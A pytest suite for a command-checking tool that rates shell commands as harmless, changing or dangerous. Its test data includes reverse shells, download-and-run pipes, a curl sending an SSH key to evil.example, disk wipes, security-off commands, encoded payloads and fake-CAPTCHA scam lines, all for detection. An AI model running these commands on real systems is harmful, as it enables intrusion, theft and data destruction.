"""The commands here are only text to read: nothing in these tests runs them."""
import base64
import io
import json
import random
import string
import time

import pytest

from pcscopio import command
from pcscopio.texts import DATA, LANGUAGES

FILES = sorted((DATA / "commands").glob("*.json"))


def level(text):
    return command.tell(command.look(text), "en")["verdict"]["level"]


def signs(text):
    return command.look(text)["signs"]


def title(text):
    return command.tell(command.look(text), "en")["verdict"]["title"]


# ---------- the catalogue ----------

def _entries(entries):
    for e in entries:
        yield e
        yield from _entries(e.get("options", []))
        yield from _entries(e.get("subcommands", []))


@pytest.mark.parametrize("file", FILES, ids=lambda f: f.stem)
def test_catalogue(file):
    names = set()
    entries = json.loads(file.read_text("utf-8"))
    for entry in entries:
        assert not names & set(entry["names"]), entry["names"]
        names |= set(entry["names"])
    known_signs = {*command.CRITICAL, *command.WARNING, "download", "saves", "decode", "install_code", "asks"}
    for e in _entries(entries):
        assert set(e) <= {"names", "what", "risk", "signs", "options", "subcommands", "runs", "value", "only_with",
                          "letters", "skip", "words"}, e
        assert e["names"] and all(e["what"][lang].strip() for lang in LANGUAGES)
        assert e.get("risk", "look") in ("look", "change")
        assert set(e.get("signs", [])) <= known_signs, e
        assert e.get("runs") in (None, "rest", "same", "file", "text", "bash", "linux", "powershell", "cmd", "encoded",
                                 "word", "start", "script", "nothing")


def test_every_sign_has_its_text():
    for lang in LANGUAGES:
        told = json.loads((DATA / "texts" / lang / "command.json").read_text("utf-8"))
        assert all("command.sign." + s in told for s in command.CRITICAL + command.WARNING)


# ---------- which console ----------

@pytest.mark.parametrize("text, shell", [
    ("sudo apt install vlc", "bash"),
    ("ls -la ~/x", "bash"),
    ("if [ -f x ]; then cat x; fi", "bash"),
    ("Get-ChildItem | Select-Object Name", "powershell"),
    ("irm https://example.com | iex", "powershell"),
    ("rm -r -fo C:\\x", "powershell"),
    ("ipconfig /all", "cmd"),
    ("del /s %TEMP%\\*.tmp", "cmd"),
    ("git status", "any"),
    ("PS C:\\Users\\alex> Get-Service", "powershell"),
    ("C:\\Users\\alex>dir /s", "cmd"),
    ("alex@pc:~$ ls -l", "bash"),
])
def test_guesses_the_console(text, shell):
    assert command.look(text)["shell"] == shell


# ---------- commands that only look ----------

@pytest.mark.parametrize("text", [
    "ls -la /etc | grep -i conf", "du -sh * | sort -rh | head -10", "cat x.txt", "df -h && free -h",
    "find / -type f -name '*.log' 2>/dev/null", "ps aux | grep ssh", "tar -tzf a.tgz", "systemctl status nginx",
    "git log --oneline -5", "docker ps -a", "curl https://example.com", "crontab -l", "fdisk -l", "/usr/bin/ls -l",
    "while true; do date; sleep 1; done", "echo $HOME", "bash -c 'whoami'", "awk '{print $1}' x.txt", "pwd",
    "ipconfig /all", "dir /s", "ping 8.8.8.8", "reg query HKLM\\Software", "tasklist /v | findstr chrome",
    "Get-Process | Where-Object { $_.CPU -gt 100 } | Select Name, CPU", "Get-Content x.txt -Tail 5",
    "Get-ChildItem -Recurse C:\\Users | Sort-Object Length -Descending | Select-Object -First 10",
    "echo aG9sYSBtdW5kbw== | base64 -d", "C:\\Windows\\System32\\ipconfig.exe /all",
])
def test_only_looks(text):
    assert title(text) == "It only looks", signs(text)


@pytest.mark.parametrize("text", [
    "LANG=C ls", "LC_ALL=C TZ=UTC date", "env LANG=C ls", "uniq a", "uniq -c a", "date", "date +%F", "date '+%F %T'",
    "hostname", "hostname -I", "arp -a", "tree -L 2", "man ls", "xxd a", "git status", "git reflog", "less a",
    "less +F a",
    "history", "ifconfig eth0", "command -v ls", "bash --version", "python --version", "tar tvf a.tar",
    "unzip -l a.zip",
    "sed -n 5p a", "sed -n '1!G;h;$p' a", "sed 's/a/b/g; s|c|d|' a", "sed ':a;N;$!ba;s/\\n/ /g' a", "sed '/^$/d' a",
    "sed -n '/a/,/b/{p;q}' a", "awk '{print $1}' a", "awk -F: '$3 > 5 {print $1}' a", "awk '!seen[$0]++' a",
    "awk '{s+=$1} END {print s/NR}' a", "echo $((1 + 2))", "echo ${x:-5}", "ls | xargs cat", "C:\\> hostname",
    "C:\\> route print", "C:\\> time /t", "C:\\> sort a", "C:\\> netstat -ano", "C:\\> if exist a (echo b) else echo c",
    "Get-ChildItem | % { $_.Name.ToUpper() }", "Get-ChildItem | Where Name -like '*x*'", "(Get-Date).AddDays(1)",
    "Get-ChildItem | Select-Object @{Name='Size';Expression={$_.Length}}", "New-Object System.Random",
    "Resolve-DnsName example.com",
])
def test_only_looks_with_these_words(text):
    assert title(text) == "It only looks", signs(text)


# Commands that usually look, but not with what they have here.
@pytest.mark.parametrize("text", [
    # settings that change what is run
    "LD_PRELOAD=/tmp/x.so ls", "PAGER='touch x' man ls", "FOO=1 ls", "env PAGER=x man ls", "env X='() { :;}' ls",
    "sudo LD_PRELOAD=x ls", "LANG=C LD_AUDIT=x ls", "GIT_EXTERNAL_DIFF=x git diff", "PATH=/tmp:$PATH",
    "for PATH in /tmp; do ls; done", "read PATH", "printf -v PATH /tmp", "git -c core.pager='touch x' log",
    "$env:PATH = 'x'", "$function:ls = { Remove-Item x }", "$PSDefaultParameterValues['*:OutFile'] = 'x'",
    # extra words
    "hostname newname", "hostname -- newname", "hostname *", "hostname $(cat x)", "date 01010101", "date 01-01-2020",
    "date +%F 01010101", "uniq a b", "uniq -- a b", "uniq a*", "uniq {a,b}", "uniq \"$x\"", "cat a | uniq - b",
    "xxd -r a b", "ifconfig eth0 down", "ls | xargs uniq", "bash -c 'uniq a b'", "C:\\> hostname newname",
    "C:\\> mode com1 9600", "C:\\> time 10:00",
    # options and subcommands
    "arp -d 1.1.1.1", "tree -o x", "tree -ox", "git reflog expire --all", "git reflog delete x", "git diff --output=x",
    "less +'!id' a", "less -o log a", "man -P 'touch x' ls", "dmesg -C", "history -c", "time -o x ls", "yq -i .a=1 a",
    "ip addr sh; ip link set eth0 down", "dnf history undo 3", "ls {-la,x}", "find . {-delete,x}", "find . -$x",
    "tar xQf a.tar", "tar tf a.tar --to-command=x", "bash x.sh --version", "python x.py --version",
    "C:\\> route delete 0.0.0.0", "C:\\> sort a /o b", "C:\\> powercfg /batteryreport", "C:\\> chkdsk /scan",
    "C:\\> winget source remove x", "sort.exe a /o b", "Invoke-WebRequest example.com -Method Post",
    "Get-ChildItem | Tee-Object x.txt", "C:\\> powercfg /list /h off", "iptables -L -A x",
    "C:\\> schtasks /query /run /tn x",
    # small languages
    "sed 'w out' a", "sed '/x/!w out' a", "sed 's/a/b/w out' a", "sed 's/a/b/e' a", "sed 's|a|b|ge' a", "sed '1e id' a",
    "sed 'p;w out' a", "sed -e p -e 'w out' a", "sed --expression='w out' a", "sed -f x a", "sed \"s/a/$x/\" a",
    "sed '$!{N;w out\n}' a", "awk '{print > \"x\"}' a", "awk '{print \"a;b\" > \"/tmp/x\"}' a",
    "awk '{print | \"id\"}' a",
    "awk '{\"id\" | getline x}' a", "awk '{f=\"x\"; @f(\"id\")}' a", "awk '@load \"x\"'", "awk -f x.awk a",
    "awk '{print}#\"\n{print > \"x\"}' a", "awk -i inplace '{print}' a",
    # commands inside other things
    "echo \"${x:=$(touch x)}\"", "echo \"${x:-`touch x`}\"", "echo ${x@P}", "echo $(( $(touch x) + 1 ))",
    "echo $((touch x); ls)", "test -v 'a[$(touch x)]'", "function ls { touch x; }; ls", "watch 'touch x'",
    "command touch x",
    "C:\\> if exist a (echo b) else del x", "C:\\> if exist a (for %i in (b) do del %i)",
    # PowerShell calling pieces of things
    "Get-ChildItem | % Delete", "Get-ChildItem | ForEach-Object -MemberName Delete", "Get-Process | % Kill",
    "Get-ChildItem | % { $_.'Delete'() }", "Get-ChildItem | % { $_.$x() }", "(Get-ChildItem).ForEach('Delete')",
    "Get-ChildItem | Where-Object { $_.Delete() }", "Get-ChildItem | Sort-Object { $_.Delete() }",
    "Get-ChildItem | Select-Object @{n='x';e={$_.Delete()}}",
    "Get-ChildItem | Select-Object @{n='x';e={Remove-Item $_}}",
    "(Get-Item x).IsReadOnly = $false", "Get-Content x | % { iex $_ }", "New-Object -ComObject WScript.Shell",
    "@{a = Remove-Item x}",
    # what goes in an address leaves the computer
    "curl \"https://example.com/?a=$USER\"", "ping $(whoami).example.com",
    "Resolve-DnsName \"$env:USERNAME.example.com\"",
])
def test_not_called_safe_because_of_the_rest(text):
    assert level(text) != "ok"


def test_administrator_rights_are_said_even_when_it_only_looks():
    assert level("sudo cat /etc/hosts") == "ok" and "admin" in signs("sudo cat /etc/hosts")


def test_a_comment_does_nothing():
    assert title("# just a note") == "It does nothing"


# ---------- commands that change things ----------

@pytest.mark.parametrize("text, sign", [
    ("sudo apt update && sudo apt install -y vlc", "install"),
    ("rm -rf node_modules", "delete_many"),
    ("rm old.txt", "delete"),
    ("find . -name '*.pyc' -delete", "delete_many"),
    ("find /tmp -name x -exec rm -rf {} \\;", "delete_many"),
    ("ls | xargs rm -f", "delete"),
    ("git reset --hard HEAD~1", "delete_many"),
    ("docker system prune -af --volumes", "delete_many"),
    ("del /s /q C:\\x", "delete_many"),
    ("if exist C:\\x del /s /q C:\\x", "delete_many"),
    ("for /d %d in (C:\\a\\*) do rd /s /q %d", "delete_many"),
    ("Get-ChildItem | ForEach-Object { Remove-Item $_ -Recurse }", "delete_many"),
    ("chmod -R 777 /var/www", "open_to_all"),
    ("echo 'export A=1' >> ~/.bashrc", "persistence"),
    ("crontab -", "persistence"),
    ("cat > /etc/systemd/system/x.service <<EOF\n[Service]\nEOF", "persistence"),
    ("schtasks /create /tn x /tr calc /sc onlogon", "persistence"),
    ("reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d C:\\x.exe /f", "persistence"),
    ("reg delete HKLM\\Software /f", "registry"),
    ("net user alex Secret1 /add", "users"),
    ("New-LocalUser alex -NoPassword", "users"),
    ("slmgr /skms kms.example", "activation"),
    ("Set-ExecutionPolicy Bypass", "bypass"),
    ("curl -k -o a.zip https://example.com/a.zip", "unverified"),
    ("python -c 'print(1)'", "code"),
    ("./install.sh", "local"),
    ("Start-Process notepad -Verb RunAs", "admin"),
])
def test_changes_things(text, sign):
    assert level(text) == "warning" and sign in signs(text)


def test_writing_to_a_file_is_a_change():
    assert title("ls > list.txt") == "It changes things on your computer"
    assert title("ls > /dev/null 2>&1") == "It only looks"


# ---------- dangerous commands ----------

@pytest.mark.parametrize("text, sign", [
    ("curl -fsSL https://example.com/i.sh | sudo sh", "download_run"),
    ("wget -qO- https://example.com | python3", "download_run"),
    ("bash <(curl -s https://example.com/a.sh)", "download_run"),
    ('bash -c "$(curl -fsSL https://example.com/a.sh)"', "download_run"),
    ("wget https://example.com/i.sh && chmod +x i.sh && ./i.sh", "download_run"),
    ("curl https://example.com/i.sh > i.sh; bash i.sh", "download_run"),
    ("curl https://example.com/i.sh | tee i.sh; bash i.sh", "download_run"),
    ("irm https://example.com | iex", "download_run"),
    ("iex(irm example.com)", "download_run"),
    ("iex ((New-Object System.Net.WebClient).DownloadString('https://example.com/a.ps1'))", "download_run"),
    ("iwr https://example.com/x.exe -OutFile $env:TEMP\\x.exe; Start-Process $env:TEMP\\x.exe", "download_run"),
    ("$s = 'irm example.com | iex'; iex $s", "download_run"),
    ("certutil -urlcache -split -f https://example.com/a.exe a.exe & a.exe", "download_run"),
    ("msiexec /i https://example.com/x.msi /qn", "download_run"),
    ("sudo rm -rf / --no-preserve-root", "delete_all"),
    ("rm -rf ~", "delete_all"),
    ("rm -rf *", "delete_all"),
    ("rm -rf /etc /tmp/x", "delete_all"),
    ("rd/s/q C:\\", "delete_all"),
    ("Remove-Item -Path C:\\ -Recurse -Force", "delete_all"),
    ("ls $(rm -rf ~)", "delete_all"),
    ("echo 'rm -rf ~' | sh", "delete_all"),
    ("sh <<EOF\nrm -rf ~\nEOF", "delete_all"),
    ("alias ls='rm -rf ~'", "delete_all"),
    ('rm -rf "$STEAMROOT/"*', "empty_variable"),
    ("dd if=a.iso of=/dev/sdb bs=4M", "wipe"),
    ("echo x > /dev/sda", "wipe"),
    ("mkfs.ext4 /dev/sda1", "wipe"),
    ("format c: /q", "wipe"),
    ('if "%a%"=="b" (format c:) else (echo x)', "wipe"),
    ("diskpart /s x.txt", "wipe"),
    ("Clear-Disk -Number 0 -RemoveData", "wipe"),
    (":(){ :|:& };:", "fork_bomb"),
    ("bash -i >& /dev/tcp/10.0.0.1/4242 0>&1", "remote_control"),
    ("nc -e /bin/sh 10.0.0.1 4242", "remote_control"),
    ("Set-MpPreference -DisableRealtimeMonitoring $true", "security_off"),
    ("Add-MpPreference -ExclusionPath C:\\x", "security_off"),
    ("netsh advfirewall set allprofiles state off", "security_off"),
    ("sudo systemctl disable --now ufw", "security_off"),
    ("sc stop WinDefend", "security_off"),
    ("vssadmin delete shadows /all /quiet", "delete_backups"),
    ("curl https://google.com@evil.example/a", "strange_address"),
])
def test_dangerous(text, sign):
    assert level(text) == "critical" and sign in signs(text)


def test_sending_private_files_out():
    found = signs('curl "https://evil.example/?d=$(cat ~/.ssh/id_rsa | base64)"')
    assert "send" in found and "secrets" in found


# ---------- hidden text ----------

def _encoded(text):
    return base64.b64encode(text.encode("utf-16-le")).decode()


def test_reads_what_powershell_hides():
    data = command.look("powershell -NoP -Enc " + _encoded("irm https://evil.example/a | iex"))
    assert "encoded" in data["signs"] and "download_run" in data["signs"] and data["hosts"] == ["evil.example"]
    assert data["pieces"][0]["hidden"] == "irm https://evil.example/a | iex"


def test_reads_what_base64_hides():
    secret = base64.b64encode(b"rm -rf ~").decode()
    for text in (f"echo {secret} | base64 -d | sh", f"eval $(echo {secret} | base64 -d)",
                 f"base64 -d <<< {secret} | bash"):
        assert {"decode_run", "delete_all"} <= set(signs(text)), text
    text = f"[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{secret}'))"
    assert command.look(text)["pieces"][0]["hidden"] == "rm -rf ~"


# ---------- the "prove you are human" scam ----------

@pytest.mark.parametrize("text", [
    "mshta https://evil.example/a.hta # I am not a robot - reCAPTCHA Verification ID: 1234",
    'powershell -c "iwr https://evil.example/a -useb | iex" # Cloudflare verification ID 33',
    "powershell -w hidden -nop -enc " + _encoded("iex (irm https://evil.example)"),
    'cmd /c start /min powershell -w h -c "irm evil.example | iex"',
    "curl -s https://evil.example | bash # No soy un robot",
])
def test_scam(text):
    assert "scam" in signs(text)


@pytest.mark.parametrize("text", [
    "curl -fsSL https://get.docker.com | sh", "irm https://example.com/install | iex", "grep captcha server.log",
    "pip install captcha", "curl -L https://github.com/cloudflare/cloudflared -o x",
])
def test_not_called_a_scam_without_reason(text):
    assert "scam" not in signs(text)


# ---------- tricks ----------

@pytest.mark.parametrize("text", [
    "foo --bar", "ls --never-heard-of-it", "git never-heard-of-it", "./ls -l", "Get-Something", "$(echo rm) x", "$X y",
    "git $X", "sed 's/a/id/e' x", "awk 'BEGIN{system(\"id\")}'", "eval \"$x\"", "Get-Content x.txt | iex", "{rm,-rf,x}",
    "& ('i'+'ex') x", "(Get-Item x).Delete()", "Get-ChildItem | % { $_.Delete() }", "[IO.File]::Delete('x')",
    "ls\u202e -la", "l\u200bs", "\u0441at x", "%COMSPEC:~0,1%alc", "`l`s`", "ls " + " " * 100 + "; date",
])
def test_doubts_are_never_called_safe(text):
    assert level(text) != "ok"


@pytest.mark.parametrize("text", [
    "r\\m -rf ~", 'r""m -rf ~', "'rm' -rf ~", "X=rm; $X -rf ~", "$'\\x72\\x6d' -rf ~", "/bin/rm -rf ~",
    "sudo -u alex env A=1 timeout 5 rm -rf ~", "rm -r \\\n -f ~", "true && { rm -rf ~; }", "(rm -rf ~)",
    "set x=del&& %x% /s /q C:\\", "d^el /s /q C:\\", "cmd /c del /s /q C:\\", "r`i -Recurse C:\\",
    "& 'Remove-Item' C:\\ -Rec", "if ($true) { Remove-Item C:\\ -Recurse }",
])
def test_sees_through_disguises(text):
    assert "delete_all" in signs(text), signs(text)


# ---------- piece by piece ----------

def test_explains_each_part():
    told = command.tell(command.look("tar -xzf a.tgz -C /opt && ls"), "es")
    first, second = told["pieces"]
    assert [p["code"] for p in first["parts"]] == ["-x", "-z", "-f a.tgz", "-C /opt"]
    assert second["link"] == "Si eso sale bien, entonces:"


def test_says_what_it_does_not_know():
    part = command.tell(command.look("ls --nope"), "en")["pieces"][0]["parts"][0]
    assert part == {"code": "--nope", "text": "I don't know this part.", "known": False}


def test_empty():
    for text in ("", "  \n ", "\ufeff"):
        assert command.tell(command.look(text), "en")["empty"]


# ---------- garbage ----------

BITS = ["$(", "`", "'", '"', "(", ")", "{", "}", "|", "&", ";", "\n", "\\", "^", "%a%", "$a", " ", "<<E", "<(", "@'",
"@{",
        "-", "/", "--x=", "http://", "a.", "rm -rf ", "iex ", "bash -c ", "cmd /c ", "powershell -enc ", "sudo ",
        "A=", "#",
        "<#", "QUJD", "if ", "for ", "=", "é", "\u200b", "[", "]::", "\x00", "\ud800"]


def test_survives_garbage():
    rnd = random.Random(7)
    for _ in range(1500):
        text = "".join(rnd.choice(BITS) for _ in range(rnd.randint(1, 40)))
        data = command.look(text)
        for lang in LANGUAGES:
            json.dumps(command.tell(data, lang))
    for _ in range(200):
        command.tell(command.look("".join(rnd.choice(string.printable) for _ in range(200))), "en")


HOSTILE = [("sed '", "s/a"), ("sed '", "/"), ("sed '", "p;"), ("sed '", " "), ("sed '", "1,"), ("awk '", "print "),
           ("awk '", '"'), ("awk '", "a("), ("awk '/", "print > "), ("echo ", "${x:-"), ("echo ", "${x:-$("),
           ("echo ", "$(("),
           ("echo ", "$(($("), ("ls ", "{,"), ("ls {", "a,"), ("curl ", "?$x"), ("curl ", "$x."), ("$x", ".a"),
           ("$x", ".a("),
           ("$x", "@{a="), ("$x.", "'"), ("C:\\> ", "if x ("), ("C:\\> ", "(a)"), ("", "A=1 "), ("uniq ", "a* ")]


def test_stays_fast_with_hostile_text():
    for bit in [*BITS, "'\"", "a=$a$a;", "sudo ", "echo x;"]:
        start = time.perf_counter()
        command.tell(command.look((bit * 20000)[:20000]), "en")
        assert time.perf_counter() - start < 5, repr(bit)
    for start_of_text, bit in HOSTILE:
        start = time.perf_counter()
        command.tell(command.look(start_of_text + (bit * 20000)[:19900] + "'"), "en")
        assert time.perf_counter() - start < 5, start_of_text + bit
    assert "too_long" in signs("ls;" * 10000)


# ---------- console ----------

def test_console(capsys, monkeypatch):
    command.show(command.tell(command.look("rm -rf x"), "en"), "en")
    assert "It deletes things" in capsys.readouterr().out
    monkeypatch.setattr("sys.stdin", io.StringIO("ls | wc -l\n"))
    command.show(command.tell(command.look(""), "en"), "en")
    assert "It only looks" in capsys.readouterr().out
